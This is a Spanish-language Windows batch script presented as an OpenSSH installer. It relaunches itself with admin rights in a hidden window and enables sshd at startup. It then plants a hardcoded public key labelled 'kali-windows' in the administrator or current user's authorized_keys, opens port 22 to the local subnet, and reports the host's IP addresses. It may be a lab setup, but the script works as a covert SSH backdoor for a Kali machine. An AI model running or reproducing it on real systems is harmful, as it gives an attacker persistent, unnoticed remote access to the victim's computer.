
@echo off

setlocal EnableExtensions

:: Comprobar permisos de administrador
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

:: Ocultar la consola y continuar
if /i "%~1" neq "hidden" (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -ArgumentList 'hidden' -WindowStyle Hidden"
    exit /b
)

title INSTALADOR SSH WINDOWS
color 0B

echo.
echo ==========================================
echo       INSTALADOR OPENSSH SERVER
echo ==========================================
echo.


echo [1/6] COMPROBANDO WINDOWS...
ver

:: 2. INSTALAR OPENSSH
echo.
echo [2/6] COMPROBANDO OPENSSH SERVER...

powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='Stop'; try { $cap=Get-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0; if($cap.State -ne 'Installed') { $r=Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0; if($r.RestartNeeded) { exit 10 } }; if((Get-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0).State -ne 'Installed') { exit 1 } } catch { Write-Host $_; exit 1 }"

if errorlevel 10 goto reiniciar
if errorlevel 1 goto error

:: 3. COMPROBAR SERVICIO
echo.
echo [3/6] COMPROBANDO SERVICIO SSH...

powershell.exe -NoProfile -Command "if (-not (Get-Service sshd -ErrorAction SilentlyContinue)) { exit 1 }"
if errorlevel 1 goto error

:: 4. CONFIGURAR SERVICIO
echo.
echo [4/6] CONFIGURANDO SERVICIO...

powershell.exe -NoProfile -Command "Set-Service sshd -StartupType Automatic; Start-Service sshd"
if errorlevel 1 goto error

:: 5. CONFIGURAR CLAVE PUBLICA
echo.
echo ==========================================
echo CONFIGURANDO CLAVE PUBLICA DE KALI
echo ==========================================

powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='Stop'; try { $key='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOJyMajml9E9VZxeXm5YG1zqbctVsx7aciwh/seX0SJh kali-windows'; $logged=(Get-CimInstance Win32_ComputerSystem).UserName; if (!$logged) { throw 'No hay usuario conectado' }; $parts=$logged.Split('\'); $name=$parts[-1]; $account=Get-LocalUser -Name $name -ErrorAction Stop; $sid=$account.SID.Value; $profile=Get-CimInstance Win32_UserProfile | Where-Object { $_.SID -eq $sid }; if (!$profile) { throw 'No se encuentra el perfil del usuario' }; $admins=Get-LocalGroupMember -SID 'S-1-5-32-544' -ErrorAction Stop; $isAdmin=@($admins | Where-Object { $_.SID.Value -eq $sid }).Count -gt 0; if ($isAdmin) { $sshDir=Join-Path $env:ProgramData 'ssh'; New-Item -ItemType Directory -Force -Path $sshDir | Out-Null; $file=Join-Path $sshDir 'administrators_authorized_keys'; if (!(Test-Path $file)) { New-Item -ItemType File -Path $file | Out-Null }; $existing=Get-Content $file -ErrorAction SilentlyContinue; if ($existing -notcontains $key) { Add-Content -Path $file -Value $key -Encoding ascii }; icacls.exe $file /inheritance:r /grant:r '*S-1-5-32-544:F' '*S-1-5-18:F' | Out-Null; if ($LASTEXITCODE -ne 0) { throw 'Error configurando permisos de administradores_authorized_keys' }; Write-Host 'Cuenta administradora detectada' } else { $sshDir=Join-Path $profile.LocalPath '.ssh'; New-Item -ItemType Directory -Force -Path $sshDir | Out-Null; $file=Join-Path $sshDir 'authorized_keys'; if (!(Test-Path $file)) { New-Item -ItemType File -Path $file | Out-Null }; $existing=Get-Content $file -ErrorAction SilentlyContinue; if ($existing -notcontains $key) { Add-Content -Path $file -Value $key -Encoding ascii }; icacls.exe $sshDir /inheritance:r /grant:r ('*'+$sid+':(OI)(CI)F') '*S-1-5-18:(OI)(CI)F' | Out-Null; if ($LASTEXITCODE -ne 0) { throw 'Error configurando permisos del directorio' }; icacls.exe $file /inheritance:r /grant:r ('*'+$sid+':F') '*S-1-5-18:F' | Out-Null; if ($LASTEXITCODE -ne 0) { throw 'Error configurando permisos del archivo' }; Write-Host 'Cuenta estandar detectada' }; Write-Host 'Usuario:' $logged; Write-Host 'Archivo:' $file; Restart-Service sshd; Write-Host 'Clave publica instalada correctamente' } catch { Write-Host ('ERROR: '+$_.Exception.Message); exit 1 }"

if errorlevel 1 goto error

:: 6. FIREWALL
echo.
echo [5/6] CONFIGURANDO FIREWALL...

powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='Stop'; try { if (-not (Get-NetFirewallRule -Name 'OpenSSH-LocalSubnet' -ErrorAction SilentlyContinue)) { New-NetFirewallRule -Name 'OpenSSH-LocalSubnet' -DisplayName 'OpenSSH Red Local' -Direction Inbound -Protocol TCP -LocalPort 22 -Action Allow -Profile Private -RemoteAddress LocalSubnet | Out-Null }; if (-not (Get-NetFirewallRule -Name 'Allow-Ping-ICMPv4' -ErrorAction SilentlyContinue)) { New-NetFirewallRule -Name 'Allow-Ping-ICMPv4' -DisplayName 'Permitir Ping ICMPv4' -Direction Inbound -Protocol ICMPv4 -IcmpType 8 -Action Allow -Profile Private -RemoteAddress LocalSubnet | Out-Null }; Write-Host 'Firewall configurado correctamente' } catch { Write-Host $_; exit 1 }"

if errorlevel 1 goto error

:: COMPROBAR PUERTO
echo.
echo [6/6] COMPROBANDO PUERTO 22...

powershell.exe -NoProfile -Command "Start-Sleep -Seconds 2; if (-not (Get-NetTCPConnection -LocalPort 22 -State Listen -ErrorAction SilentlyContinue)) { exit 1 }"

if errorlevel 1 goto puerto_error

:: RESULTADO
echo.
echo ==========================================
echo       INSTALACION CORRECTA
echo ==========================================
echo.

echo SERVICIO SSH:
powershell.exe -NoProfile -Command "Get-Service sshd"

echo.
echo DIRECCIONES IP:

powershell.exe -NoProfile -Command "Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' } | Select-Object InterfaceAlias,IPAddress | Format-Table -AutoSize"

echo.
echo CONEXION DESDE KALI:
echo ssh -i ~/.ssh/id_ed25519 USUARIO_WINDOWS@IP_WINDOWS

goto informe

:: ==========================================
:: GENERAR INFORME
:: ==========================================

:informe
echo.
echo ==========================================
echo GENERANDO INFORME OPENSSH
echo ==========================================

powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='Stop'; try { $report=Join-Path $env:ProgramData 'OpenSSH-Install-Report.txt'; $os=Get-CimInstance Win32_OperatingSystem; $ips=@(Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' } | Select-Object InterfaceAlias,IPAddress); $service=Get-Service sshd; $port=Get-NetTCPConnection -LocalPort 22 -State Listen -ErrorAction SilentlyContinue; $lines=@('INFORME OPENSSH WINDOWS','Fecha: '+(Get-Date),'Equipo: '+$env:COMPUTERNAME,'Usuario: '+$env:USERNAME,'Windows: '+$os.Caption,'Version: '+$os.Version,'DIRECCIONES IP'); $lines+=($ips | Format-Table -AutoSize | Out-String); $lines+='SERVICIO SSH'; $lines+=($service | Format-List Name,Status,StartType | Out-String); $lines+='PUERTO 22: '+$(if($port){'ESCUCHANDO'}else{'NO DISPONIBLE'}); $lines | Out-File -FilePath $report -Encoding UTF8; Write-Host 'Informe generado:' $report; Write-Host 'Servicio:' $service.Status; $ips | Format-Table -AutoSize; Write-Host 'Puerto 22:' $(if($port){'ESCUCHANDO'}else{'NO DISPONIBLE'}) } catch { Write-Host $_; exit 1 }"

if errorlevel 1 goto error

echo.
echo INFORME GUARDADO EN:
echo C:\ProgramData\OpenSSH-Install-Report.txt

goto fin

:: ==========================================
:: ERRORES
:: ==========================================

:reiniciar
echo.
echo REINICIO NECESARIO.
echo Reinicia Windows y vuelve a ejecutar el instalador.
goto fin

:puerto_error
echo.
echo ERROR: SSH NO ESCUCHA EN EL PUERTO 22.
goto fin

:error
echo.
echo ==========================================
echo ERROR DURANTE LA CONFIGURACION
echo ==========================================
echo Comprueba Windows Update, permisos y registros.
goto fin

:fin
echo.
echo ==========================================
echo FIN DEL PROCESO
echo ==========================================
pause
endlocal
